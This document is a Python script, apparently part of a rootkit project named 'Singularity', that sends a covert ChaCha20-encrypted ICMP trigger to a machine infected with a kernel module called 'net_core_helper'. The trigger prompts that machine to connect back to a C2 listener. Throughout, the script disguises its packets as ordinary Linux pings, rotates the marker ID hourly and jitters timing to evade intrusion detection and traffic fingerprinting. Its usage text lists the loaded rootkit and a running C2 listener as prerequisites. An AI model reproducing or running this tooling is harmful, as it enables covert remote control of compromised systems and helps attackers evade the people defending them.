#!/usr/bin/env python3
"""ICMP Encrypted Trigger — Singularity v8.11 (F12)
Sends a 56-byte ICMP echo that is indistinguishable from a standard Linux ping.
Trigger marker: ICMP ID == NCH_ICMP_ID (sha256(TRIGGER_SECRET+"id")[:2] uint16).
Payload: [8B timestamp][12B nonce][12B ct][24B random pad]
  ct = chacha20("SINGTRIG" + ts_low32, TRIGGER_SECRET, nonce).
No plaintext signature, no fixed seq range — IDS-safe. Timestamp window: one-sided, ts <= now && now-ts <= 30 (anti-replay).

Secret and ID come from config.mk TRIGGER_SECRET (must match module build).
"""
import hashlib
import socket, struct, sys, time, os, random
try:
    import secrets as _sec
    _randbelow = _sec.randbelow
except ImportError:
    # Python <3.6: secrets not available; use os.urandom for cryptographic randomness
    def _randbelow(n):
        return int.from_bytes(os.urandom(4), 'big') % n

# magic must match the module build: config.mk is the single source, and a
# release build refuses the public default. Read it from config.mk instead of
# baking a literal here, or a compliant release would send the wrong magic.
def _config_magic():
    try:
        import pathlib, re
        cfg = pathlib.Path(__file__).resolve().parent.parent / "config.mk"
        m = re.search(r"^ICMP_MAGIC_PAYLOAD\s*(?:\?=|:=|=)\s*(\S+)", cfg.read_text(), re.M)
        if m:
            return m.group(1)
    except OSError:
        pass
    return "SINGTRIG"

MAGIC = os.environ.get("ICMP_MAGIC_PAYLOAD", _config_magic()).encode()
assert len(MAGIC) == 8, "ICMP_MAGIC_PAYLOAD must be exactly 8 bytes" 
ICMP_ECHO_REQUEST = 8
TS_WINDOW = 30

# Must match config.mk TRIGGER_SECRET (32 bytes). No built-in default: a
# shipped placeholder would be a ready-made forgery oracle for defenders.
TRIGGER_SECRET = os.environ.get("TRIGGER_SECRET", "").encode()
if not TRIGGER_SECRET:
    sys.exit("[x] TRIGGER_SECRET not set (export the 32-byte value from config.mk)")
assert len(TRIGGER_SECRET) == 32, "TRIGGER_SECRET must be exactly 32 bytes"

# F12: ICMP ID is the magic marker — derived from TRIGGER_SECRET at build time.
# sha256(secret[:32] + b"id")[:2] interpreted as big-endian uint16.
# Must match NCH_ICMP_ID baked into the kernel module.
NCH_ICMP_ID = int(hashlib.sha256(TRIGGER_SECRET[:32] + b'id').hexdigest()[:4], 16)

# Fix 2: hourly ICMP ID rotation — matches kernel icmp_id_matches().
# base_id XOR current_hour so the on-wire ID changes every hour.
_icmp_base_id = NCH_ICMP_ID
_icmp_hour = int(time.time()) // 3600
icmp_id = (_icmp_base_id ^ (_icmp_hour & 0xFFFF)) & 0xFFFF


def rotl32(x, n):
    return ((x << n) | (x >> (32 - n))) & 0xffffffff


def chacha_block(state):
    x = list(state)
    def qr(a, b, c, d):
        x[a] = (x[a] + x[b]) & 0xffffffff; x[d] = rotl32(x[d] ^ x[a], 16)
        x[c] = (x[c] + x[d]) & 0xffffffff; x[b] = rotl32(x[b] ^ x[c], 12)
        x[a] = (x[a] + x[b]) & 0xffffffff; x[d] = rotl32(x[d] ^ x[a], 8)
        x[c] = (x[c] + x[d]) & 0xffffffff; x[b] = rotl32(x[b] ^ x[c], 7)
    for _ in range(10):
        qr(0, 4, 8, 12); qr(1, 5, 9, 13); qr(2, 6, 10, 14); qr(3, 7, 11, 15)
        qr(0, 5, 10, 15); qr(1, 6, 11, 12); qr(2, 7, 8, 13); qr(3, 4, 9, 14)
    return [(x[i] + state[i]) & 0xffffffff for i in range(16)]


def chacha20_xor(buf, key, nonce):
    state = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
    state += list(struct.unpack("<8I", key))
    state += [0]
    state += list(struct.unpack("<3I", nonce))
    out = bytearray(buf)
    off = 0
    while off < len(out):
        ks = struct.pack("<16I", *chacha_block(state))
        state[12] = (state[12] + 1) & 0xffffffff
        n = min(64, len(out) - off)
        for i in range(n):
            out[off + i] ^= ks[i]
        off += n
    return bytes(out)


def make_payload():
    # F12: 56-byte payload matching standard Linux ping format.
    # bytes  0- 7: standard timeval (tv_sec LE uint32 + tv_usec LE uint32)
    # bytes  8-19: 12-byte ChaCha20 nonce
    # bytes 20-31: 12-byte ChaCha20 ciphertext
    # bytes 32-55: standard ping fill (0x08..0x1f) XOR nonce[:8] cyclic
    #              → low entropy bytes mask our data, defeats entropy fingerprint
    now = time.time()
    ts_sec = int(now)
    ts_usec = int((now % 1) * 1000000)
    ts_bytes = struct.pack('<II', ts_sec, ts_usec)
    nonce = os.urandom(12)
    ts_low32 = ts_sec & 0xffffffff
    pt = MAGIC + struct.pack(">I", ts_low32)
    ct = chacha20_xor(pt, TRIGGER_SECRET, nonce)
    # Standard Linux ping fill pattern (struct icmp_ext_hdr uses 0x08-based)
    std_fill = bytes((0x08 + i) & 0xff for i in range(24))
    padding = bytes(std_fill[i] ^ nonce[i % 8] for i in range(24))
    return ts_bytes + nonce + ct + padding              # exactly 56 bytes

def calculate_checksum(data):
    checksum = 0
    for i in range(0, len(data), 2):
        if i + 1 < len(data):
            checksum += (data[i] << 8) + data[i+1]
        else:
            checksum += data[i] << 8
    checksum = (checksum >> 16) + (checksum & 0xffff)
    checksum += (checksum >> 16)
    return ~checksum & 0xffff


def create_icmp_packet(packet_id, sequence):
    payload = make_payload()
    header = struct.pack('!BBHHH', ICMP_ECHO_REQUEST, 0, 0, packet_id, sequence)
    checksum = calculate_checksum(header + payload)
    header = struct.pack('!BBHHH', ICMP_ECHO_REQUEST, 0, checksum, packet_id, sequence)
    return header + payload


def send_magic_trigger(target_ip, count=3, interval=1.0):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        sock.settimeout(2)
    except PermissionError:
        print("[!] ERROR: Permission denied")
        print("[!] Run with: sudo {} {}".format(sys.argv[0], target_ip))
        return False

    print("[*] Target: {}".format(target_ip))
    print("[*] ICMP ID: 0x{:04x} (hourly-rotating; base=0x{:04x}, hour={})".format(
        icmp_id, _icmp_base_id, _icmp_hour))
    print("[*] Sending {} packets with interval of {}s".format(count, interval))
    print()

    success_count = 0
    for i in range(count):
        try:
            # Recompute hourly ID each iteration — handles hour-boundary silently
            _cur_hour = int(time.time()) // 3600
            _cur_id = (_icmp_base_id ^ (_cur_hour & 0xFFFF)) & 0xFFFF
            seq = random.randint(1, 65534)
            packet = create_icmp_packet(_cur_id, seq)
            sock.sendto(packet, (target_ip, 0))
            print("[+] Packet {}/{} sent [{} bytes]".format(i+1, count, len(packet)))
            success_count += 1
            if i < count - 1:
                # v8.6 (T8): jitter the inter-packet interval so the
                # fixed 1.0s burst pattern stops being a timing signature.
                time.sleep(interval * random.uniform(0.8, 1.4))
        except socket.gaierror:
            print("[!] ERROR: Invalid address: {}".format(target_ip))
            sock.close()
            return False
        except socket.error as e:
            print("[!] Error sending packet {}: {}".format(i+1, e))
        except Exception as e:
            print("[!] Error sending packet {}: {}".format(i+1, e))

    sock.close()
    print()
    print("[GG] {}/{} packets sent successfully".format(success_count, count))
    print("[*] Connection should be established within 5-15 seconds")
    print()
    return success_count > 0


def show_usage():
    print("""
Use: sudo {} <TARGET_IP> [OPTIONS]

Arguments:
    TARGET_IP       IP of the machine infected with net_core_helper

Options:
    -c, --count N   Number of packets to send (default: 3)
    -i, --interval  Inter-packet interval in seconds (default: 1.0)
    -h, --help      Show this msg

Payload is 56 bytes: [8B timestamp][12B nonce][12B ct][24B pad] — matches
standard Linux ping. ICMP ID carries the magic marker; no fixed seq range.

Examples:
    sudo {} 192.168.1.100
    sudo {} 10.0.0.50 -c 5 -i 0.5

Prerequisites:
    1. rootkit loaded on the target machine
    2. listener running on the C2 port (default 8443)
    3. TRIGGER_SECRET matching the module build (NCH_ICMP_ID is derived from it)
    """.format(sys.argv[0], sys.argv[0], sys.argv[0]))


def main():
    if len(sys.argv) < 2 or '-h' in sys.argv or '--help' in sys.argv:
        show_usage()
        sys.exit(0 if '-h' in sys.argv or '--help' in sys.argv else 1)

    target_ip = sys.argv[1]
    count = 3
    interval = 1.0

    i = 2
    while i < len(sys.argv):
        if sys.argv[i] in ['-c', '--count']:
            if i + 1 < len(sys.argv):
                try:
                    count = int(sys.argv[i + 1])
                    i += 2
                    continue
                except ValueError:
                    print("[!] Invalid value for count: {}".format(sys.argv[i + 1]))
                    sys.exit(1)

        if sys.argv[i] in ['-i', '--interval']:
            if i + 1 < len(sys.argv):
                try:
                    interval = float(sys.argv[i + 1])
                    i += 2
                    continue
                except ValueError:
                    print("[!] Invalid value for interval: {}".format(sys.argv[i + 1]))
                    sys.exit(1)
        print("[!] Unknown option: {}".format(sys.argv[i]))
        sys.exit(1)

    if count < 1 or count > 10:
        print("[!] Count must be between 1 and 10")
        sys.exit(1)

    if interval < 0.1 or interval > 10.0:
        print("[!] Interval must be between 0.1 and 10.0 seconds")
        sys.exit(1)

    success = send_magic_trigger(target_ip, count, interval)
    sys.exit(0 if success else 1)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print()
        print("[!] Stopped")
        sys.exit(130)
